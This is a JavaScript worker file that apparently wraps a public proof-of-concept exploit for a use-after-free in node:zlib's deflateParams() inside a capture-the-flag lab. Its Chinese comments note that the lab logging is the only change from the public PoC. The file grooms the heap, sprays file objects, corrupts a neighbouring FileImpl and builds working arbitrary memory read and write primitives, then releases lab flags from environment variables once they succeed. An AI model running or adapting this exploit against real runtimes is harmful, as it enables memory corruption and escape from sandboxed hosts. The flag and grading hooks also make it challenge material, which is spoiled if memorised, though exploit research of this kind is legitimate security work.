// node:zlib deflateParams() UAF — write/read

import zlib from 'node:zlib';
import fs from 'node:fs';

const LARGE_SIZE = 160;
const FILEIMPL_COUNT = 30000;
const NUM_TARGETS = 8;  // Try 8 targets for ~97% success rate
const TARGET_OFFSET = 0x20;  // Offset to hit FileImpl's function pointer


// ==== lab 附加（与公开 PoC 的唯一差异；PoC 逻辑本身原样）====
// [access] 行供容器内 supervisor 做崩溃归因（有 start 无 done = 崩溃时在途）；
// [award] 行是节点证据成立的持久记录（判分器读 workerd 日志）。
let __seq = 0;
function __access(ev, extra = "") {
  console.log(`[access] id=poc-zlib#${ev === "start" ? ++__seq : __seq} ev=${ev}${extra ? " " + extra : ""}`);
}
function __award(node, flag) {
  if (flag) console.log(`[award] node=${node} flag=${flag}`);
}

export default {
  async fetch(request, env) {
    if (new URL(request.url).pathname === "/health") {
      return new Response(JSON.stringify({ service: "poc-zlib", status: "alive" }), { headers: { "Content-Type": "application/json" } });
    }
    __access("start");
    try {
      return await runShapingTest(env);
    } finally {
      __access("done");
    }
  }
};

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// FileImpl layout: vtable(8), refcount(8), discriminator(8), data.ptr(8), data.size_(8), data.disposer(8)
// data.size_ is at offset 32 from FileImpl base
// Returns { sizeOffset, fileImplOffset, filePath } if found, null otherwise
function findAdjacentFileImpl(victimFd, victimPath, files) {
  const log = console.log;
  const buf = new Uint8Array(8);
  const view = new DataView(buf.buffer);
  const SCAN_MAX = 64 * 1024;
  const NEW_SIZE = LARGE_SIZE - 1;  // Size to truncate to for verification

  log(`[*] Scanning for adjacent FileImpl (checking ${files.length} files)...`);

  for (let offset = 0; offset < SCAN_MAX; offset += 8) {

    // Read 8 bytes at current offset
    fs.readSync(victimFd, buf, { position: offset });

    const value = view.getBigUint64(0, true);  // true = little endian
    if (value !== BigInt(LARGE_SIZE)) continue;

    // Found potential data.size_ = LARGE_SIZE
    // Verify by truncating each file and checking if this value changes
    for (const filePath of files) {
      // Skip the victim file itself
      if (filePath === victimPath) continue;

      // Truncate the file to NEW_SIZE
      fs.truncateSync(filePath, NEW_SIZE);

      // Re-read the value at the same offset
      fs.readSync(victimFd, buf, { position: offset });
      const newValue = view.getBigUint64(0, true);

      if (newValue === BigInt(NEW_SIZE)) {
        // Found it! This offset corresponds to this file's FileImpl.data.size_
        log(`[+] FOUND adjacent FileImpl at offset 0x${offset.toString(16)}`);
        log(`[+] FileImpl base at offset 0x${(offset - 32).toString(16)}`);
        log(`[+] Linked to file: ${filePath}`);
        return {
          sizeOffset: offset,
          fileImplOffset: offset - 32,
          filePath
        };
      }

      // Restore the file size
      fs.truncateSync(filePath, LARGE_SIZE);
    }
  }

  log('[-] No adjacent FileImpl found');
  return null;
}

// read64 / write64 over OOB access
function makeReadWrite(victimFd, targetFd, ptrOffset, sizeOffset) {
  const buf = new Uint8Array(8);
  const view = new DataView(buf.buffer);

  function read64(address) {
    // Write address to target's data.ptr via victim's OOB write
    view.setBigUint64(0, address, true);
    fs.writeSync(victimFd, buf, 0, 8, ptrOffset);

    // Read from target file - reads from arbitrary address
    const result = new Uint8Array(8);
    fs.readSync(targetFd, result, 0, 8, 0);
    const resultView = new DataView(result.buffer);
    return resultView.getBigUint64(0, true);
  }

  function write64(address, value) {
    // Write address to target's data.ptr via victim's OOB write
    view.setBigUint64(0, address, true);
    fs.writeSync(victimFd, buf, 0, 8, ptrOffset);

    // Write to target file - writes to arbitrary address
    view.setBigUint64(0, value, true);
    fs.writeSync(targetFd, buf, 0, 8, 0);
  }

  return { read64, write64 };
}

// Step 1-3: Create padding and target deflates
function createTargets(input) {
  const log = console.log;
  let paddingOutputs = [];

  // Step 1: Create padding deflates before targets
  log('[*] Step 1: Create 500 padding deflates');
  for (let i = 0; i < 500; i++) {
    const d = new zlib.DeflateRaw({ level: 0, memLevel: 1, windowBits: 9 });
    const h = d._handle;
    const out = new Uint8Array(LARGE_SIZE);
    h.write(0, input, 0, input.length, out, 0, out.length);
    paddingOutputs.push(out);
  }
  log('[+] Created 500 padding deflates');

  // Step 2: Create TARGET deflates
  log(`[*] Step 2: Create ${NUM_TARGETS} TARGET deflates`);

  // MARKER: Allocate 0x1337 bytes right before targets so we can find them in trace
  const targetMarker = new Uint8Array(0x1337);
  log('[*] MARKER allocated (0x1337 bytes) - next 8 x 160-byte allocs are TARGETS');

  const targets = [];
  for (let i = 0; i < NUM_TARGETS; i++) {
    const d = new zlib.DeflateRaw({ level: 0, memLevel: 1, windowBits: 9 });
    const h = d._handle;
    const out = new Uint8Array(LARGE_SIZE);
    // Use input size 3 for all targets (important for exploit)
    // Use offset 0x20 to hit FileImpl's function pointer
    const targetInput = new Uint8Array(3).fill(0x41);
    h.write(0, targetInput, 0, targetInput.length, out, TARGET_OFFSET, out.length - TARGET_OFFSET);
    targets.push({ deflate: d, handle: h, outputBuffer: out });
    log(`[+] Target ${i} created (input size 3, output offset 0x${TARGET_OFFSET.toString(16)})`);
  }

  // Step 3: Create more padding deflates after targets
  log('[*] Step 3: Create 3500 more padding deflates');
  for (let i = 0; i < 3500; i++) {
    const d = new zlib.DeflateRaw({ level: 0, memLevel: 1, windowBits: 9 });
    const h = d._handle;
    const out = new Uint8Array(LARGE_SIZE);
    h.write(0, input, 0, input.length, out, 0, out.length);
    paddingOutputs.push(out);
  }
  log('[+] Created 3500 more padding deflates');

  return { targets, paddingOutputs };
}

// Step 4: Trigger GC via memory pressure (no globalThis.gc needed)
async function triggerGC() {
  const log = console.log;
  log('[*] Step 4: Trigger GC via memory pressure');

  // Allocate lots of 1MB buffers to force GC
  for (let round = 0; round < 5; round++) {
    const pressure = [];
    for (let i = 0; i < 50; i++) {
      pressure.push(new ArrayBuffer(1024 * 1024)); // 1MB each = 50MB per round
    }
    await sleep(50);
  }
  log('[+] Memory pressure applied - GC should have run');
}

// Step 5: Spray FileImpl objects
async function sprayFileImpl() {
  const log = console.log;
  log('[*] Step 5: Allocate FileImpl objects');

  const files = [];
  for (let i = 0; i < FILEIMPL_COUNT; i++) {
    if (i % 1000 == 0) {
      await sleep(10);
    }
    const path = `/tmp/test_${i}.bin`;
    fs.writeFileSync(path, new Uint8Array(LARGE_SIZE).fill(0x42));
    files.push(path);
  }
  log(`[+] Created ${FILEIMPL_COUNT} files`);

  return files;
}

// Step 6: Try UAF write on each target, check for corruption
async function tryUAFWrite(targets, files) {
  const log = console.log;
  log('[*] Step 6: Try UAF write on each target');

  let success = false;
  let hitTarget = -1;
  let corruptedFile = -1;

  for (let t = 0; t < NUM_TARGETS; t++) {
    log(`[*] Trying target ${t}...`);

    // Trigger params() on this target - this is the UAF write!
    targets[t].handle.params(6, 0);
    await sleep(10);

    // Check if any file got corrupted (check if length changed)
    for (let i = 0; i < files.length; i++) {
      const stat = fs.statSync(files[i]);
      if (stat.size !== LARGE_SIZE) {
        log(`[+] TARGET ${t} HIT! FILE ${i} CORRUPTED! Size: ${stat.size} (expected ${LARGE_SIZE})`);
        success = true;
        hitTarget = t;
        corruptedFile = i;
        break;
      }
    }

    if (success) {
      log(`[+] SUCCESS! Target ${hitTarget} landed on FileImpl, corrupted file ${corruptedFile}`);
      break;
    } else {
      log(`[-] Target ${t} missed`);
    }
  }

  if (!success) {
    log('[-] All targets missed - no corruption detected');
  }

  return { success, hitTarget, corruptedFile };
}

async function runShapingTest(env) {
  const log = console.log;

  log('[*] node:zlib UAF — write/read');
  log(`[*] NUM_TARGETS = ${NUM_TARGETS}`);
  log(`[*] FILEIMPL_COUNT = ${FILEIMPL_COUNT}`);
  log('');

  // Common input buffer
  const input = new Uint8Array(16);
  input.fill(0x41);

  // Step 1-3: Create targets
  let { targets, paddingOutputs } = createTargets(input);

  // Clear references to output buffers
  for (let t of targets) {
    t.outputBuffer = null;
  }
  paddingOutputs = null;  // Free padding buffers too

  // Step 4: Trigger GC
  await triggerGC();
  await sleep(50);

  // Step 5: Spray FileImpl
  const files = await sprayFileImpl();
  await sleep(100);

  // Step 6: Try UAF write
  const { success, hitTarget, corruptedFile } = await tryUAFWrite(targets, files);

  // Return early if corruption failed
  if (!success || corruptedFile < 0) {
    log('[-] Corruption failed');
    return new Response(JSON.stringify({ success: false, error: 'No corruption detected' }, null, 2) + '\n');
  }

  // Step 7: Search for adjacent FileImpl
  log('[*] Step 7: Search for adjacent FileImpl');
  const victimPath = files[corruptedFile];
  const victimFd = fs.openSync(victimPath, 'r+');
  const adjacentInfo = findAdjacentFileImpl(victimFd, victimPath, files);

  if (!adjacentInfo) {
    log('[-] No adjacent FileImpl found');
    fs.closeSync(victimFd);
    return new Response(JSON.stringify({ success: false, error: 'No adjacent FileImpl' }, null, 2) + '\n');
  }

  log(`[+] SUCCESS! Found adjacent FileImpl`);
  log(`[+] Can now corrupt ${adjacentInfo.filePath} through victim file`);

  // Step 8: read64 / write64
  log('[*] Step 8: read64 / write64');
  const targetFd = fs.openSync(adjacentInfo.filePath, 'r+');
  const ptrOffset = adjacentInfo.sizeOffset - 8;  // data.ptr is 8 bytes before data.size_
  const { read64, write64 } = makeReadWrite(victimFd, targetFd, ptrOffset, adjacentInfo.sizeOffset);
  log(`[+] ptrOffset: 0x${ptrOffset.toString(16)}`);
  log(`[+] sizeOffset: 0x${adjacentInfo.sizeOffset.toString(16)}`);

  const ptrBuf = new Uint8Array(8);
  fs.readSync(victimFd, ptrBuf, { position: ptrOffset });
  const ptrView = new DataView(ptrBuf.buffer);
  const heapLeak = ptrView.getBigUint64(0, true);
  log(`[+] Heap leak (data.ptr): 0x${heapLeak.toString(16)}`);

  const MAGIC = 0x4344454647484950n;
  const before = read64(heapLeak);
  log(`[read]  0x${heapLeak.toString(16)} -> 0x${before.toString(16)}`);
  write64(heapLeak, MAGIC);
  log(`[write] 0x${heapLeak.toString(16)} <- 0x${MAGIC.toString(16)}`);
  const after = read64(heapLeak);
  const ok = after === MAGIC;
  log(`[read]  0x${heapLeak.toString(16)} -> 0x${after.toString(16)} ${ok ? '✅' : '❌'}`);

  // lab 附加：证据成立即下发节点 flag（N2-a：UAF 写读成立；N3：堆指针泄露 + 回读一致）
  const flags = {};
  if (ok) {
    flags.N2_ZLIB = env.FLAG15_N2_ZLIB || "";
    flags.N3 = env.FLAG15_N3 || "";
    __award("N2_ZLIB", flags.N2_ZLIB);
    __award("N3", flags.N3);
  }
  const result = {
    status: ok ? 'write/read' : 'RW_MISMATCH',
    flags,
    hitTarget,
    corruptedFile,
    adjacentFile: adjacentInfo.filePath,
    heapLeak: '0x' + heapLeak.toString(16),
    rwAddr: '0x' + heapLeak.toString(16),
    readBefore: '0x' + before.toString(16),
    wrote: '0x' + MAGIC.toString(16),
    readBack: '0x' + after.toString(16),
    ptrOffset: '0x' + ptrOffset.toString(16),
    sizeOffset: '0x' + adjacentInfo.sizeOffset.toString(16),
  };

  return new Response(JSON.stringify(result, null, 2) + '\n');
}
